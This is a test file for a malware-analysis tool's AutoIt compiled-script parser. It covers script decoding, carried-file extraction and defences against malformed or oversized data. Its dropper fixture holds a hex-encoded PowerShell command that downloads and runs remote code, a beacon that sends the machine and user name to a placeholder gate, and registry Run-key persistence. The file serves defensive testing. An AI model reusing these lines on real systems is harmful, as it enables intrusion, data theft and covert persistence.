'use strict';
// ════════════════════════════════════════════════════════════════════════════
// autoit-script.test.js — compiled AutoIt scripts (src/renderers/
// autoit-script.js): the examples (EA06 in a resource, EA05 in the overlay,
// a bare .a3x) read as built by scripts/misc/generate_autoit_examples.py;
// the script comes back as source text and the carried files byte for byte;
// data that lies (sizes, lengths, line counts, checksums, compression that
// points before its start or claims gigabytes, tokens Loupe does not know,
// a header whose magic or keys were changed) is read as far as it goes and
// says what was not read, within the caps.
// ════════════════════════════════════════════════════════════════════════════

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { loadModules } = require('../helpers/load-bundle.js');

const REPO = path.resolve(__dirname, '..', '..');
const ctx = loadModules([
  'src/constants.js',
  'src/util/bytes.js',
  'src/inner-files.js',
  'src/renderers/autoit-script.js',
], { expose: ['AutoItScript', 'InnerFiles', 'PARSER_LIMITS', 'analysisIncomplete'] });
const { AutoItScript: A, PARSER_LIMITS: L } = ctx;
const B = require('../helpers/autoit-builder.js')(A);
const plain = (x) => JSON.parse(JSON.stringify(x === undefined ? null : x));
const read = (rel) => new Uint8Array(fs.readFileSync(path.join(REPO, rel)));
const findings = () => ({ risk: 'low', externalRefs: [], interestingStrings: [], metadata: {} });
const text = (d) => new TextDecoder().decode(d);
const SCRIPT = (lines) => B.entry('EA06', { data: B.tokens(lines) });
const NOEXEC = B.entry('EA06', { name: '>>>AUTOIT NO CMDEXECUTE<<<', path: 'C:\\t\\a.tmp' });

const DROPPER_TEXT = [
  '#NoTrayIcon',
  '#RequireAdmin',
  'Global Const $SGATE = "http://update-check.example.invalid/gate.php"',
  'Global $SDROP = @TempDir & "\\svc-helper.bat"',
  'Global $SCMD = BinaryToString("0x' + Buffer.from("powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')").toString('hex').toUpperCase() + '")',
  'FileInstall(".\\payload\\svc-helper.bat", $SDROP, 1)',
  'FileInstall(".\\payload\\readme.txt", @TempDir & "\\readme.txt", 1)',
  'Func _BEACON($SURL)',
  '\tLocal $OHTTP = ObjCreate("WinHttp.WinHttpRequest.5.1")',
  '\t$OHTTP.Open("POST", $SURL, False)',
  '\t$OHTTP.Send("id=" & @ComputerName & "&user=" & @UserName)',
  '\tReturn $OHTTP.ResponseText',
  'EndFunc',
  'Func _PERSIST()',
  '\tRegWrite("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "SvcHelper", "REG_SZ", $SDROP)',
  'EndFunc',
  'If Not FileExists($SDROP) Then Exit -1',
  '_PERSIST()',
  'Local $SREPLY = _BEACON($SGATE)',
  'If StringLen($SREPLY) > 0 Then Run(@ComSpec & " /c " & $SCMD, "", @SW_HIDE)',
  'Local $IWAIT = 10 - 3',
  'Sleep($IWAIT * 1000)',
].join('\n') + '\n';

// ── The examples ────────────────────────────────────────────────────────────

test('EA06 in the SCRIPT resource: entries, script text, facts, carried files', () => {
  const b = read('examples/pe/autoit-dropper.exe');
  // The resource leaf as the PE reader lists it.
  // (.rsrc at 0x600: the directory, then the data at +104.)
  const at = 0x600 + 104;
  const pe = { resources: { leaves: [{ typeId: 10, typeName: 'RC Data', typeIsNamed: false, nameStr: 'SCRIPT', fileOffset: at, size: 0x9AC - 104 }] },
    coff: { machine: 0x14C }, optional: { subsystem: 2 }, sections: [{ name: '.text' }] };
  const m = A.analyse(b, { format: 'pe', pe, overlayStart: b.length });
  assert.equal(m.format, 'EA06');
  assert.equal(m.signature, 'standard');
  assert.deepEqual(plain(m.where), { kind: 'resource', offset: at, size: 0x9AC - 104, resourceType: 'RCDATA', resourceName: 'SCRIPT', label: 'resource RCDATA / SCRIPT', trailer: 'AU3!EA06' });
  assert.deepEqual(plain(m.entries.map(e => [e.kind, e.name, e.compressed, e.size, e.crcOk, e.created])), [
    ['option', '>>>AUTOIT NO CMDEXECUTE<<<', false, 0, null, '2023-11-14T22:13:20Z'],
    ['script', '>>>AUTOIT SCRIPT<<<', true, 2123, true, '2023-11-14T22:13:20Z'],
    ['file', '.\\payload\\svc-helper.bat', true, 118, true, '2023-11-13T22:13:20Z'],
    ['file', '.\\payload\\readme.txt', true, 63, true, '2023-11-13T22:13:20Z'],
  ]);
  assert.equal(m.entries[2].path, 'C:\\Users\\builder\\project\\payload\\svc-helper.bat');
  assert.equal(m.script.text, DROPPER_TEXT);
  assert.equal(m.script.lines, 22);
  assert.ok(m.script.ok);
  assert.deepEqual(plain(m.directives), ['#NoTrayIcon', '#RequireAdmin']);
  assert.deepEqual(plain(m.functions), ['_BEACON', '_PERSIST']);
  assert.equal(m.files, 2);
  assert.equal(m.options.length, 1);
  assert.deepEqual(plain(m.calls.slice(0, 2)), [['FileInstall', 2], ['BinaryToString', 1]]);
  assert.deepEqual(plain(m.stub), { compiledStub: true, interpreter: true, arch: 'x86', upx: false, console: false, compiledScript: null });
  assert.deepEqual(plain(m.problems.concat(m.limits)), []);
  // The script text is not in the model's JSON (it is a member's bytes).
  assert.ok(!JSON.stringify(m).includes('_BEACON($SURL)'));

  const members = A.innerFiles(m, b);
  assert.deepEqual(plain(members.map(e => e.path)), ['script.au3', 'payload/svc-helper.bat', 'payload/readme.txt']);
  assert.equal(text(members[0].read()), DROPPER_TEXT);
  assert.match(text(members[1].read()), /^@echo off\r\nrem inert example/);
  assert.equal(text(members[2].read()), 'Inert example file carried by an AutoIt script (FileInstall).\r\n');
});

test('EA05 in the overlay: source text, MD5 key material, a carried file', () => {
  const b = read('examples/pe/autoit-legacy.exe');
  const m = A.analyse(b, { format: 'pe', overlayStart: 0x600 });
  assert.equal(m.format, 'EA05');
  assert.equal(m.where.kind, 'overlay');
  assert.equal(m.where.offset, 0x600);
  assert.equal(m.where.offset + m.where.size, b.length);
  assert.equal(m.script.kind, 'source');
  assert.match(m.script.text, /^; Inert example \(AutoIt 3\.2\.4 era, source text\)\r\n\$url = "http:\/\/legacy\.example\.invalid\/update\.txt"\r\n/);
  assert.deepEqual(plain(m.entries.map(e => [e.kind, e.name, e.crcOk])), [['script', '>AUTOIT SCRIPT<', true], ['file', 'C:\\build\\tools\\helper.vbs', true]]);
  const members = A.innerFiles(m, b);
  assert.deepEqual(plain(members.map(e => e.path)), ['script.au3', 'build/tools/helper.vbs']);
  assert.match(text(members[1].read()), /WScript\.Echo "http:\/\/legacy\.example\.invalid\/next"/);
});

test('a bare .a3x: detected by its bytes, read whole', () => {
  const b = read('examples/autoit/launcher.a3x');
  assert.ok(A.isA3x(b));
  const m = A.analyse(b, { format: 'a3x' });
  assert.equal(m.where.kind, 'file');
  assert.equal(m.where.size, b.length);
  assert.match(m.script.text, /^#NoTrayIcon\nLocal \$SURL = "https:\/\/cdn\.example\.invalid\/stage2\.a3x"\n/);
  assert.match(m.script.text, /ShellExecute\(@AutoItExe, '\/AutoIt3ExecuteScript "' & @AppDataDir & '\\stage2\.a3x"'\)\n$/);
  // Not an .a3x: other bytes, a cut header.
  assert.ok(!A.isA3x(read('examples/pe/autoit-dropper.exe')));
  assert.ok(!A.isA3x(b.subarray(0, 40)));
  // The signature without an entry that reads (written with other keys):
  // an .a3x whose entries are said not to read.
  const bare = B.concat([b.subarray(0, 40), new Uint8Array(64)]);
  assert.equal(JSON.stringify(A.a3xHeader(bare)), JSON.stringify({ at: 0, gen: 'EA06', sig: 'standard', magic: 'standard', entries: false }));
  const f = findings();
  A.apply(f, bare, { format: 'a3x' });
  assert.match(f.incomplete[0].why || JSON.stringify(f.incomplete), /starts as a compiled AutoIt script \(EA06\), but no entry of it reads/);
  assert.equal(f.incomplete[0].severity, 'medium');
});

test('apply: metadata, members tagged, autoitInfo; nothing incomplete', () => {
  const f = findings();
  const m = A.apply(f, read('examples/autoit/launcher.a3x'), { format: 'a3x' });
  assert.equal(f.autoitInfo, m);
  assert.match(f.metadata['AutoIt Script'], /^AutoIt 3\.2\.6 or later/);
  assert.equal(f._innerFiles.length, 1);
  assert.ok(f._innerFiles.every(e => e.source === 'autoit'));
  assert.equal(f.incomplete, undefined);
});

// ── Tokens back to text ─────────────────────────────────────────────────────

test('tokens: case restored for built-ins, macros and keywords; signs put back; strings quoted', () => {
  const d = B.tokens([
    [{ kw: 'LOCAL' }, { v: 'X' }, { op: '=' }, { op: '+' }, { n: -5 }],
    [{ v: 'Y' }, { op: '=' }, { v: 'X' }, { op: '+' }, { n: -1 }],
    [{ v: 'S' }, { op: '=' }, { s: 'say "hi"' }, { op: '&' }, { s: 'it\'s "x"' }, { op: '&' }, { mac: 'CRLF' }],
    [{ fn: 'DLLCALL' }, { op: '(' }, { s: 'k32' }, { op: ')' }, { op: '[' }, { n: 0 }, { op: ']' }],
    [{ v: 'O' }, { prop: 'Run' }, { op: '(' }, { op: ')' }],
    [{ fn: 'NOTABUILTIN' }, { op: '(' }, { op: ')' }],
  ]);
  const t = A.detokenise(d, false);
  assert.deepEqual(plain(t.problems), []);
  assert.equal(t.text, 'Local $X = -5\n$Y = $X - 1\n$S = \'say "hi"\' & "it\'s ""x""" & @CRLF\nDllCall("k32")[0]\n$O.Run()\nNOTABUILTIN()\n');
});

test('tokens: blocks are indented, the depth is capped', () => {
  const t = A.detokenise(B.tokens([
    [{ kw: 'FUNC' }, { ufn: 'F' }, { op: '(' }, { op: ')' }],
    [{ kw: 'SWITCH' }, { v: 'A' }],
    [{ kw: 'CASE' }, { n: 1 }],
    [{ kw: 'RETURN' }],
    [{ kw: 'ENDSWITCH' }],
    [{ kw: 'ENDFUNC' }],
  ]), false);
  assert.equal(t.text, 'Func F()\n\tSwitch $A\n\t\tCase 1\n\t\t\tReturn\n\tEndSwitch\nEndFunc\n');
  assert.deepEqual(plain(t.functions), ['F']);
  const deep = A.detokenise(B.tokens(Array.from({ length: 200 }, () => [{ kw: 'WHILE' }, { n: 1 }])), false);
  assert.equal(deep.lines, 200);
  assert.ok(deep.text.split('\n')[199].startsWith('\t'.repeat(32) + 'While'));
  assert.ok(!deep.text.split('\n')[199].startsWith('\t'.repeat(33)));
});

// ── Hostile data ────────────────────────────────────────────────────────────

const analyseStub = (data) => A.analyse(B.stub(data), { format: 'pe' });
// A host for a stand-in PE as the PE reader would describe it: resource
// leaves (`leaves`: [{ at, size, name }]), where the overlay starts, an
// Authenticode signature (`cert`: [offset, size]).
const peHost = (b, o) => {
  const opt = o || {};
  return {
    format: 'pe', overlayStart: opt.overlay === undefined ? b.length : opt.overlay,
    pe: {
      resources: { leaves: (opt.leaves || []).map(x => ({ typeId: 10, nameStr: x.name || 'SCRIPT', fileOffset: x.at, size: x.size })) },
      dataDirectories: [{}, {}, {}, {}, opt.cert ? { rva: opt.cert[0], size: opt.cert[1] } : { rva: 0, size: 0 }],
    },
  };
};

test('a line count that lies: read to the end of the tokens, said', () => {
  const t = A.detokenise(B.tokens([[{ kw: 'EXIT' }]], 1_000_000_000), false);
  assert.equal(t.lines, 1);
  assert.match(t.problems[0], /ends after 1 of the 1,000,000,000 lines it declares/);
});

test('a string length that lies, an unknown token: said, the lines before kept', () => {
  const lie = B.concat([B.u32(2), B.name(0x30, 'EXIT'), Uint8Array.of(0x7F, 0x36), B.u32(0x7FFFFFFF), Uint8Array.of(0x41, 0)]);
  const t = A.detokenise(lie, false);
  assert.equal(t.lines, 1);
  assert.match(t.problems[0], /past line 2 of 2: a name or string claims 2,147,483,647 characters/);
  const unk = A.detokenise(B.tokens([[{ kw: 'EXIT' }], [{ raw: Uint8Array.of(0x99) }]]), false);
  assert.match(unk.problems[0], /an unknown token 0x99/);
  assert.equal(unk.text, 'Exit\n');
  const m = analyseStub(B.script('EA06', [SCRIPT([[{ kw: 'EXIT' }], [{ raw: Uint8Array.of(0x99) }]])]));
  assert.equal(m.script.ok, false);
  const f = findings();
  A.apply(f, B.stub(B.script('EA06', [SCRIPT([[{ kw: 'EXIT' }], [{ raw: Uint8Array.of(0x99) }]])])), { format: 'pe' });
  assert.equal(f.incomplete[0].severity, 'medium');
  assert.match(f.incomplete[0].why, /unknown token 0x99/);
});

test('compression: a distance before the start, a stream cut short, an unknown method', () => {
  const back = B.stream('EA06', 100, (put) => { put(1, 1); put(0x41, 8); put(0, 1); put(50, 15); put(0, 2); });
  const r = A.decompress(back, 1 << 20);
  assert.match(r.problem, /points 50 bytes back from byte 1/);
  const cut = B.literals('EA06', new Uint8Array(100)).subarray(0, 40);
  assert.match(A.decompress(cut, 1 << 20).problem, /ends after \d+ of the 100 bytes/);
  const unknown = B.concat([B.ascii('JB01'), B.u32(5), new Uint8Array(8)]);
  assert.match(A.decompress(unknown, 1 << 20).problem, /a method Loupe does not know/);
  // EA05's literal flag is 0, EA06's 1.
  assert.equal(text(A.decompress(B.literals('EA05', B.ascii('hello')), 100).data), 'hello');
  assert.equal(text(A.decompress(B.literals('EA06', B.ascii('hello')), 100).data), 'hello');
});

test('compression: a size that claims gigabytes allocates what is written, a bomb stops at the cap', () => {
  const lie = B.literals('EA06', B.ascii('abc'));
  lie.set([0xFF, 0xFF, 0xFF, 0xF0], 4);
  const r = A.decompress(lie, 0xFFFFFFFF);
  assert.equal(r.data.length, 3);
  assert.ok(r.data.buffer.byteLength <= 1 << 20);
  assert.match(r.problem, /ends after 3 of the 4,294,967,280 bytes/);
  const t0 = Date.now();
  const bomb = B.bomb('EA06', 0xFFFFFFFF, 3000);           // ~200 KB that unpacks to ~50 MB
  const big = A.decompress(bomb, 8 * 1024 * 1024);
  assert.equal(big.data.length, 8 * 1024 * 1024);
  assert.match(big.limit, /the first 8,388,608 were read/);
  assert.ok(Date.now() - t0 < 5000);
});

test('a script that unpacks past the cap is read to it and said (info)', () => {
  const bomb = B.bomb('EA06', 0x7FFFFFFF, Math.ceil(L.AUTOIT_MAX_SCRIPT_BYTES / 16619) + 2);
  const e = B.entry('EA06', { data: B.ascii('x'), stored: bomb, size: 0x7FFFFFFF });
  const t0 = Date.now();
  const f = findings();
  const m = A.apply(f, B.stub(B.script('EA06', [e])), { format: 'pe' });
  assert.ok(Date.now() - t0 < 20000);
  assert.equal(m.script.bytes, L.AUTOIT_MAX_SCRIPT_BYTES);
  assert.ok(m.script.limits.some(x => /the first 33,554,432 were read/.test(x)));
  assert.ok(f.incomplete.some(x => x.severity === 'info' && /read only in part/.test(x.what)));
});

test('entries that lie: a name length, a stored size past the end, a checksum', () => {
  const bad = B.entry('EA06', { name: '>>>AUTOIT SCRIPT<<<', nameLen: 0x00FFFFFF, data: B.tokens([[{ kw: 'EXIT' }]]) });
  const m1 = analyseStub(B.script('EA06', [NOEXEC, bad]));
  assert.equal(m1.entries.length, 1);
  assert.match(m1.problems.join(' '), /claims a name of 16,777,215 characters/);
  assert.match(m1.problems.join(' '), /no script entry/);

  const past = B.entry('EA06', { name: 'payload.exe', path: 'C:\\p.exe', data: B.ascii('MZ'), storedSize: 0x10000000 });
  const m2 = analyseStub(B.script('EA06', [SCRIPT([[{ kw: 'EXIT' }]]), past]));
  assert.match(m2.entries[1].bad, /runs past the end of the file/);
  const members = A.innerFiles(m2, B.stub(B.script('EA06', [SCRIPT([[{ kw: 'EXIT' }]]), past])));
  assert.equal(members[1].read(), null);

  const crc = B.entry('EA06', { name: 'a.txt', data: B.ascii('hello'), crc: 1 });
  const m3 = analyseStub(B.script('EA06', [SCRIPT([[{ kw: 'EXIT' }]]), crc]));
  assert.equal(m3.entries[1].crcOk, false);
  assert.match(m3.problems[0], /do not match their Adler-32 \(a\.txt\)/);
});

test('more entries than the cap: the rest counted, not read', () => {
  const tiny = B.entry('EA06', { name: 'f', path: 'p', data: B.ascii('x'), compressed: false });
  const n = L.AUTOIT_MAX_ENTRIES + 5;
  const parts = [SCRIPT([[{ kw: 'EXIT' }]])];
  for (let i = 0; i < n; i++) parts.push(tiny);
  const t0 = Date.now();
  const m = analyseStub(B.script('EA06', parts));
  assert.ok(Date.now() - t0 < 15000);
  assert.equal(m.entries.length, L.AUTOIT_MAX_ENTRIES);
  assert.match(m.limits[0], /more than 10,000 entries; the ones after the first 10,000 were not read/);
});

test('a changed signature is read and said; a changed magic is found by the entries when the stub is there', () => {
  const sig = new Uint8Array(16).fill(0x11);
  const m1 = analyseStub(B.script('EA06', [NOEXEC, SCRIPT([[{ kw: 'EXIT' }]])], { sig }));
  assert.equal(m1.signature, 'changed');
  assert.equal(m1.script.text, 'Exit\n');
  assert.match(m1.notes[0], /signature before "AU3!" was changed/);

  const magic = B.script('EA06', [NOEXEC, SCRIPT([[{ kw: 'EXIT' }]])], { sig, subtype: 'XX99' });
  const m2 = analyseStub(magic);
  assert.equal(m2.script.text, 'Exit\n');
  assert.match(m2.notes[0], /magic was changed/);
  // Without the stub's strings (a program that is not AutoIt) the bytes
  // are not searched for entries.
  assert.equal(A.analyse(B.stub(magic, { plain: true }), { format: 'pe' }), null);
});

test('a stub with changed keys, a stub without its script, the bare interpreter', () => {
  const rekeyed = B.script('EA06', [B.entry('EA06', { fileKey: 0x1234, data: B.tokens([[{ kw: 'EXIT' }]]) })]);
  const f = findings();
  const m = A.apply(f, B.stub(rekeyed), { format: 'pe' });
  assert.equal(m.format, null);
  assert.match(m.problems[0], /compiled-script stub, but no compiled script was found/);
  assert.equal(f.incomplete[0].severity, 'medium');

  // The bare interpreter: a parsed PE with no SCRIPT resource and nothing
  // appended (the positive evidence the claim needs).
  const bare = B.stub(new Uint8Array(0), { strings: 'nothing to see' });
  const g = findings();
  const mi = A.apply(g, bare, peHost(bare));
  assert.ok(mi.interpreterOnly);
  assert.equal(g.incomplete, undefined);
  assert.match(g.metadata['AutoIt'], /interpreter/);

  assert.equal(A.analyse(B.stub(new Uint8Array(4096), { plain: true }), { format: 'pe' }), null);
});

test('a file cut inside the script data: the entry is unreadable and said', () => {
  const whole = B.stub(B.script('EA06', [SCRIPT([[{ s: 'x'.repeat(4000) }]])]));
  const cut = whole.subarray(0, whole.length - 2000);
  const f = findings();
  const m = A.apply(f, cut, { format: 'pe' });
  assert.match(m.entries[0].bad, /runs past the end of the file/);
  assert.equal(A.innerFiles(m, cut)[0].read(), null);
  assert.ok(f.incomplete.some(x => x.severity === 'medium'));
});

test('many headers: each list that reads is read, to a cap; headers that do not read are noted', () => {
  const one = B.script('EA06', [SCRIPT([[{ kw: 'EXIT' }]])]);
  const junk = B.concat([Uint8Array.from(A.SIG), B.ascii('AU3!EA06'), new Uint8Array(40)]);
  const parts = [];
  for (let i = 0; i < 500; i++) parts.push(junk);
  parts.push(one);
  const m = analyseStub(B.concat(parts));
  assert.equal(m.script.text, 'Exit\n');
  const many = [];
  for (let i = 0; i < 100; i++) many.push(one);
  const m2 = analyseStub(B.concat(many));
  assert.equal(m2.scripts.length, 16);
  assert.match(m2.limits.join(' '), /more than 16 lists of compiled script data; the first 16 were read/);
  // Lists of carried files only: read, their files members.
  const files = B.script('EA06', [B.entry('EA06', { name: 'a.txt', data: B.ascii('x') })]);
  const m3 = analyseStub(B.concat([one, files, files]));
  assert.equal(m3.groups.length, 3);
  assert.equal(m3.files, 2);
  assert.equal(m3.scriptCount, undefined);
  // Headers whose entries do not read: noted, not rated.
  const liar = B.script('EA06', [B.entry('EA06', { name: 'a.txt', data: B.ascii('x'), nameLen: 0xFFFFFF })]);
  const m4 = analyseStub(B.concat([one, liar, liar]));
  assert.match(m4.limits.join(' '), /2 other AutoIt script headers are in the file \(at byte [\d,]+, [\d,]+\) whose entries do not read/);
});
